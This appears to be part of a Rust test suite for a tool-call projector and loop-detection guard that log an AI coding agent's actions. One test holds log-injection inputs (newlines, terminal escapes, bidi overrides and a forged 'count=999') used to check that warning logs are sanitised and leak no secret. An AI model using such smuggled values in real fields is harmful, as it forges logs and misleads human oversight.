            assert_eq!(
                (report.db_error_count, report.turn_closed_dropped_count),
                (0, 0),
                "{shape}: {report:?}"
            );
            assert_eq!(report.persisted_count, 2, "{shape}");
            let rows = fixture.rows();
            assert_eq!(rows.len(), 1, "{shape}: {rows:?}");
            let mut row = rows[0].1.as_object().expect("row").clone();
            for key in ["id", "toolName", "durationMs", "exitCode"] {
                row.remove(key);
            }
            shown.push(row);
        }
        assert_eq!(shown[0], shown[1]);
        assert_eq!(shown[1], shown[2]);
        assert_eq!(shown[0]["status"], "completed");
        let output = shown[0]["output"]["text"].as_str().expect("output");
        assert!(output.starts_with("before [REDACTED sha256:"), "{output}");
        assert!(output.ends_with("] after\n"), "{output}");
    }

    #[tokio::test]
    async fn a_repeated_call_number_in_another_attempt_gets_its_own_row() {
        let fixture = Fixture::new("attempts");
        for (attempt, output) in ["first\n", "second\n"].into_iter().enumerate() {
            let [(_, events), ..] = signals(output);
            let mut projector = fixture.projector();
            fixture.apply(&mut projector, events).await;
            let rows = fixture.rows();
            assert_eq!(rows.len(), attempt + 1, "{rows:?}");
            assert_eq!(rows[attempt].1["output"]["text"], output);
            assert_eq!(rows[0].1["output"]["text"], "first\n");
        }
        let rows = fixture.rows();
        assert_ne!(rows[0].1["id"], rows[1].1["id"]);
    }

    #[tokio::test]
    async fn a_call_after_the_turn_closed_is_dropped_and_reported() {
        let fixture = Fixture::new("closed");
        fixture
            .db
            .complete_session_turn(
                &fixture.session_id,
                &fixture.thread_id,
                &fixture.turn_id,
                "done",
                None,
                None,
            )
            .expect("complete turn");
        let [(_, events), ..] = signals("late\n");
        let sent = events.len();
        let mut projector = fixture.projector();
        let report = fixture.apply(&mut projector, events).await;
        assert_eq!(report.turn_closed_dropped_count, sent);
        assert!(fixture.rows().is_empty());
    }

    #[tokio::test]
    async fn a_call_inside_a_started_sub_agent_belongs_to_its_thread() {
        let fixture = Fixture::new("child");
        let mut projector = fixture.projector();
        let mut parser = LiveProgressParser::new(StreamDialect::ClaudeStreamJson);
        let tool_use = |id: &str, name: &str, input: Value, parent: Option<&str>| {
            json!({
                "type": "assistant",
                "parent_tool_use_id": parent,
                "message": { "content": [{
                    "type": "tool_use", "id": id, "name": name, "input": input,
                }] },
            })
        };
        let events: Vec<NormalizedProgressEvent> = [
            tool_use(
                "agent-1",
                "Agent",
                json!({ "subagent_type": "explorer", "description": "look" }),
                None,
            ),
            tool_use(
                "call-1",
                "Read",
                json!({ "file_path": "/w/a.rs" }),
                Some("agent-1"),
            ),
            tool_use("call-2", "Read", json!({ "file_path": "/w/b.rs" }), None),
        ]
        .iter()
        .flat_map(|frame| parser.observe_value(frame))
        .collect();
        fixture.apply(&mut projector, events).await;
        let mut threads: Vec<(String, Value)> = fixture
            .rows()
            .into_iter()
            .map(|(thread, item)| (thread, item["title"].clone()))
            .collect();
        threads.sort_by_key(|(_, title)| title.to_string());
        assert_eq!(
            threads,
            [
                ("agent-1".to_string(), json!("Read a.rs")),
                (fixture.thread_id.clone(), json!("Read b.rs")),
            ]
        );
    }

    #[tokio::test]
    async fn a_start_and_end_saved_together_make_one_row_with_both_events() {
        let fixture = Fixture::new("together");
        let mut start = call(ToolAction::Other);
        start.status = NormalizedItemStatus::InProgress;
        let end = call(ToolAction::Other);
        let mut projector = fixture.projector();
        let mut report = LiveProgressDrainReport::default();
        projector
            .apply_tool_calls(&fixture.db, vec![start, end], &mut report)
            .await;
        assert_eq!(
            (report.persisted_count, report.db_error_count),
            (2, 0),
            "{report:?}"
        );
        let rows = fixture.rows();
        assert_eq!(rows.len(), 1, "{rows:?}");
        assert_eq!(rows[0].1["status"], "completed");
        assert!(rows[0].1["durationMs"].is_u64(), "{rows:?}");
        let events: Vec<String> = fixture
            .db
            .with_conn(|conn| {
                let mut statement = conn.prepare(
                    "SELECT type FROM events WHERE session_id = ?1 \
                     AND payload LIKE '%\"kind\":\"tool_call\"%' ORDER BY seq",
                )?;
                let types = statement
                    .query_map(params![fixture.session_id], |row| row.get(0))?
                    .collect::<Result<Vec<String>, _>>()?;
                Ok(types)
            })
            .expect("events");
        assert_eq!(events, ["agent.item.started", "agent.item.completed"]);
    }

    #[tokio::test]
    async fn every_queued_call_is_counted_after_the_turn_closed() {
        let fixture = Fixture::new("closed-together");
        let running = |id: &str| {
            let mut call = call(ToolAction::Other);
            call.call_id = id.to_string();
            call.status = NormalizedItemStatus::InProgress;
            call
        };
        let mut projector = fixture.projector();
        let mut report = LiveProgressDrainReport::default();
        projector
            .apply_tool_calls(&fixture.db, vec![running("a")], &mut report)
            .await;
        fixture
            .db
            .complete_session_turn(
                &fixture.session_id,
                &fixture.thread_id,
                &fixture.turn_id,
                "done",
                None,
                None,
            )
            .expect("complete turn");
        let queued = vec![running("b"), running("a"), running("c")];
        projector
            .apply_tool_calls(&fixture.db, queued, &mut report)
            .await;
        assert_eq!(
            (
                report.persisted_count,
                report.turn_closed_dropped_count,
                report.db_error_count
            ),
            (1, 3, 0),
            "{report:?}"
        );
        assert_eq!(fixture.rows().len(), 1);
    }

    #[tokio::test]
    async fn waiting_for_the_last_rows_stops_only_when_nothing_moves() {
        use std::sync::atomic::{AtomicUsize, Ordering};

        let handled = Arc::new(AtomicUsize::new(0));
        let moving = Arc::clone(&handled);
        let handle = tokio::spawn(async move {
            for _ in 0..8 {
                tokio::time::sleep(Duration::from_millis(100)).await;
                moving.fetch_add(1, Ordering::Relaxed);
            }
            LiveProgressDrainReport::default()
        });
        let report = super::super::drain_live_progress_consumer(
            handle,
            &handled,
            Duration::from_millis(600),
        )
        .await;
        assert!(!report.timed_out);
        assert_eq!(handled.load(Ordering::Relaxed), 8);
    }

    fn read_call(
        call_id: &str,
        tool_name: &str,
        path: &str,
        input: Option<Value>,
        status: NormalizedItemStatus,
        output: Option<&str>,
        error: Option<&str>,
    ) -> NormalizedToolCall {
        NormalizedToolCall {
            call_id: call_id.to_string(),
            parent_child_id: None,
            status,
            tool_name: tool_name.to_string(),
            title: format!("Read {path}"),
            input,
            output: output.map(str::to_string),
            error: error.map(str::to_string),
            duration_ms: None,
            action: ToolAction::FileRead {
                path: path.to_string(),
                start_line: None,
                end_line: None,
            },
        }
    }

    #[test]
    fn loop_guard_warns_once_on_three_identical_calls_and_normalizes_json_order() {
        let mut guard = ToolCallLoopGuard::default();
        let cwd = Path::new("/w");
        let known = KnownSecrets::default();
        let c1 = read_call(
            "c1",
            "Read",
            "src/lib.rs",
            Some(json!({ "b": 2, "a": 1 })),
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        let c2 = read_call(
            "c2",
            " read ",
            "./src//lib.rs",
            Some(json!({ "a": 1, "b": 2 })),
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        let c3 = read_call(
            "c3",
            "READ",
            "src/lib.rs",
            Some(json!({ "b": 2, "a": 1 })),
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        let c4 = read_call(
            "c4",
            "Read",
            "src/lib.rs",
            Some(json!({ "a": 1, "b": 2 })),
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );

        assert!(guard.observe(Some("t1"), &c1, cwd, &known).is_none());
        assert!(guard.observe(Some("t1"), &c2, cwd, &known).is_none());
        let warning = guard
            .observe(Some("t1"), &c3, cwd, &known)
            .expect("warning on 3rd repeat");
        assert_eq!(warning.tool_kind, "file_read");
        assert_eq!(warning.thread_id, "t1");
        assert_eq!(warning.repeat_count, LOOP_GUARD_THRESHOLD);
        assert_eq!(guard.warning_count(), 1);
        assert_eq!(guard.last_warning(), Some(&warning));
        assert!(guard.observe(Some("t1"), &c4, cwd, &known).is_none());
        assert_eq!(guard.warning_count(), 1);
    }

    #[test]
    fn loop_guard_does_not_warn_when_args_or_outcomes_change() {
        let mut guard = ToolCallLoopGuard::default();
        let cwd = Path::new("/w");
        let known = KnownSecrets::default();

        for (idx, path) in ["a.rs", "b.rs", "c.rs"].into_iter().enumerate() {
            let item = read_call(
                &format!("read-{idx}"),
                "Read",
                path,
                None,
                NormalizedItemStatus::Completed,
                Some("same"),
                None,
            );
            assert!(guard.observe(Some("t1"), &item, cwd, &known).is_none());
        }

        for (idx, output) in ["err1", "err1", "err2", "err1", "err1"]
            .into_iter()
            .enumerate()
        {
            let mut item = call(ToolAction::Command {
                command: "cargo test".to_string(),
                cwd: Some(".".to_string()),
                exit_code: Some(1),
            });
            item.call_id = format!("build-{idx}");
            item.tool_name = "Bash".to_string();
            item.status = NormalizedItemStatus::Failed;
            item.output = Some(output.to_string());
            item.error = Some(output.to_string());
            assert!(guard.observe(Some("t1"), &item, cwd, &known).is_none());
        }

        for (idx, exit_code) in [1, 1, 2, 1, 1].into_iter().enumerate() {
            let mut item = call(ToolAction::Command {
                command: "cargo check".to_string(),
                cwd: Some(".".to_string()),
                exit_code: Some(exit_code),
            });
            item.call_id = format!("exit-{idx}");
            item.tool_name = "Bash".to_string();
            item.status = NormalizedItemStatus::Failed;
            item.output = Some("failed".to_string());
            item.error = Some("failed".to_string());
            assert!(guard.observe(Some("t1"), &item, cwd, &known).is_none());
        }

        let running = read_call(
            "run-1",
            "Read",
            "x.rs",
            None,
            NormalizedItemStatus::InProgress,
            Some("same"),
            None,
        );
        for _ in 0..4 {
            assert!(guard.observe(Some("t1"), &running, cwd, &known).is_none());
        }

        assert_eq!(guard.warning_count(), 0);
        assert!(guard.last_warning().is_none());
    }

    #[test]
    fn loop_guard_skips_opaque_file_edits_without_input_or_diff() {
        let mut guard = ToolCallLoopGuard::default();
        let cwd = Path::new("/w");
        let known = KnownSecrets::default();

        for (idx, output) in ["test fail 1", "test fail 2", "test fail 3"]
            .into_iter()
            .enumerate()
        {
            let mut edit = call(ToolAction::FileEdit {
                changes: vec![FileChange {
                    path: "src/main.rs".to_string(),
                    change: FileChangeKind::Modify,
                    previous_path: None,
                    diff: None,
                    additions: None,
                    deletions: None,
                }],
            });
            edit.call_id = format!("edit-{idx}");
            edit.tool_name = "Edit".to_string();
            edit.input = None;
            edit.output = Some("updated".to_string());
            assert!(guard.observe(Some("t1"), &edit, cwd, &known).is_none());

            let mut test_run = call(ToolAction::Command {
                command: "cargo test".to_string(),
                cwd: Some(".".to_string()),
                exit_code: Some(101),
            });
            test_run.call_id = format!("test-{idx}");
            test_run.tool_name = "Bash".to_string();
            test_run.status = NormalizedItemStatus::Failed;
            test_run.output = Some(output.to_string());
            assert!(guard.observe(Some("t1"), &test_run, cwd, &known).is_none());
        }

        assert_eq!(guard.warning_count(), 0);
    }

    #[test]
    fn loop_guard_separates_counts_by_thread_id_and_bounds_threads() {
        let mut guard = ToolCallLoopGuard::default();
        let cwd = Path::new("/w");
        let known = KnownSecrets::default();

        for thread in ["child-1", "child-2", "child-3"] {
            let item = read_call(
                &format!("call-{thread}"),
                "Read",
                "AGENTS.md",
                None,
                NormalizedItemStatus::Completed,
                Some("same"),
                None,
            );
            assert!(guard.observe(Some(thread), &item, cwd, &known).is_none());
        }
        assert_eq!(guard.warning_count(), 0);

        let repeat_2 = read_call(
            "call-child-1-2",
            "Read",
            "AGENTS.md",
            None,
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        let repeat_3 = read_call(
            "call-child-1-3",
            "Read",
            "AGENTS.md",
            None,
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        assert!(
            guard
                .observe(Some("child-1"), &repeat_2, cwd, &known)
                .is_none()
        );
        let warning = guard
            .observe(Some("child-1"), &repeat_3, cwd, &known)
            .expect("warns on 3rd repeat in same thread");
        assert_eq!(warning.thread_id, "child-1");
        assert_eq!(guard.warning_count(), 1);

        for idx in 0..24 {
            let item = read_call(
                &format!("t-{idx}"),
                "Read",
                "AGENTS.md",
                None,
                NormalizedItemStatus::Completed,
                Some("same"),
                None,
            );
            let _ = guard.observe(Some(&format!("thread-{idx}")), &item, cwd, &known);
            assert!(guard.tracked_threads_len() <= LOOP_GUARD_MAX_THREADS);
        }
        assert_eq!(guard.tracked_threads_len(), LOOP_GUARD_MAX_THREADS);
    }

    #[test]
    fn loop_guard_sanitizes_quotes_and_omits_digests_from_warning_log() {
        let mut guard = ToolCallLoopGuard::default();
        let secret = secret();
        let known = KnownSecrets::default();
        let injected_tool = "Read\r\n\x1b[31m\u{2028}\u{202E} fake count=999";
        let injected_session = format!("sess\r\n {secret} count=999");
        let injected_turn = "turn\x1b[31m\u{2028} x=1";
        let injected_thread = "thread\u{202E}\n y=2";
        for idx in 0..LOOP_GUARD_THRESHOLD {
            let item = read_call(
                &format!("sec-{idx}"),
                injected_tool,
                "a.rs",
                None,
                NormalizedItemStatus::Failed,
                Some(&secret),
                Some(&secret),
            );
            let _ = guard.observe(Some(injected_thread), &item, Path::new("/w"), &known);
        }
        let warning = guard.last_warning().expect("warning emitted");
        let line = format_loop_warning_log(&known, &injected_session, injected_turn, warning);
        for forbidden in ["\r", "\n", "\x1b", "\u{2028}", "\u{202E}"] {
            assert!(!line.contains(forbidden), "{line:?}");
        }
        assert!(!line.contains(&secret), "{line}");
        assert!(!line.contains("call_digest"), "{line}");
        assert!(!line.contains("outcome_digest"), "{line}");
        assert!(line.contains("tool=\"Read[31m fake count=999\""), "{line}");
        assert!(line.contains("thread=\"thread y=2\""), "{line}");
        assert!(line.contains("turn=\"turn[31m x=1\""), "{line}");
        assert!(line.ends_with(" count=3"), "{line}");
    }

    #[test]
    fn loop_guard_bounds_tracked_entries_and_expires_old_calls() {
        let mut guard = ToolCallLoopGuard::default();
        let cwd = Path::new("/w");
        let known = KnownSecrets::default();

        for idx in 0..200 {
            let item = read_call(
                &format!("c-{idx}"),
                "Read",
                &format!("file-{idx}.rs"),
                None,
                NormalizedItemStatus::Completed,
                Some("ok"),
                None,
            );
            assert!(guard.observe(Some("t1"), &item, cwd, &known).is_none());
            assert!(guard.tracked_len() <= LOOP_GUARD_MAX_ENTRIES);
        }
        assert_eq!(guard.tracked_len(), LOOP_GUARD_MAX_ENTRIES);

        let target = read_call(
            "target-1",
            "Read",
            "target.rs",
            None,
            NormalizedItemStatus::Completed,
            Some("same"),
            None,
        );
        assert!(guard.observe(Some("t1"), &target, cwd, &known).is_none());
        for idx in 0..=LOOP_GUARD_WINDOW {
            let filler = read_call(
                &format!("filler-{idx}"),
                "Read",
                "other.rs",
                None,
                NormalizedItemStatus::Completed,
                Some("other"),
                None,
            );
            let _ = guard.observe(Some("t1"), &filler, cwd, &known);
        }
        let mut target_2 = target.clone();
        target_2.call_id = "target-2".to_string();
        assert!(guard.observe(Some("t1"), &target_2, cwd, &known).is_none());
        let mut target_3 = target.clone();
        target_3.call_id = "target-3".to_string();
        assert!(guard.observe(Some("t1"), &target_3, cwd, &known).is_none());
        let mut target_4 = target;
        target_4.call_id = "target-4".to_string();
        let warning = guard
            .observe(Some("t1"), &target_4, cwd, &known)
            .expect("warns on third call after expiry");
        assert_eq!(warning.repeat_count, LOOP_GUARD_THRESHOLD);
    }

    #[tokio::test]
    async fn projector_records_loop_warning_without_failing_turn_or_altering_items() {
        let fixture = Fixture::new("loop-warning");
        let mut projector = fixture.projector();
        let mut events = Vec::new();
        for idx in 1..=4 {
            let mut started = read_call(
                &format!("loop-{idx}"),
                "Read",
                "same.rs",
                None,
                NormalizedItemStatus::InProgress,
                None,
                None,
            );
            let ended = read_call(
                &format!("loop-{idx}"),
                "Read",
                "same.rs",
                None,
                NormalizedItemStatus::Completed,
                Some("same output\n"),
                None,
            );
            started.title = "Read same.rs".to_string();
            events.push(NormalizedProgressEvent::ToolCall(Box::new(started)));
            events.push(NormalizedProgressEvent::ToolCall(Box::new(ended)));
        }
        let report = fixture.apply(&mut projector, events).await;
        assert_eq!(report.db_error_count, 0);
        assert_eq!(report.turn_closed_dropped_count, 0);
        assert_eq!(report.loop_warning_count, 1);
        assert_eq!(projector.tool_calls.loop_guard.warning_count(), 1);
        assert!(super::super::live_progress_drain_error(&report).is_none());
        let rows = fixture.rows();
        assert_eq!(rows.len(), 4);
        assert!(
            rows.iter()
                .all(|(_, item)| item.get("loopWarning").is_none())
        );
    }
}
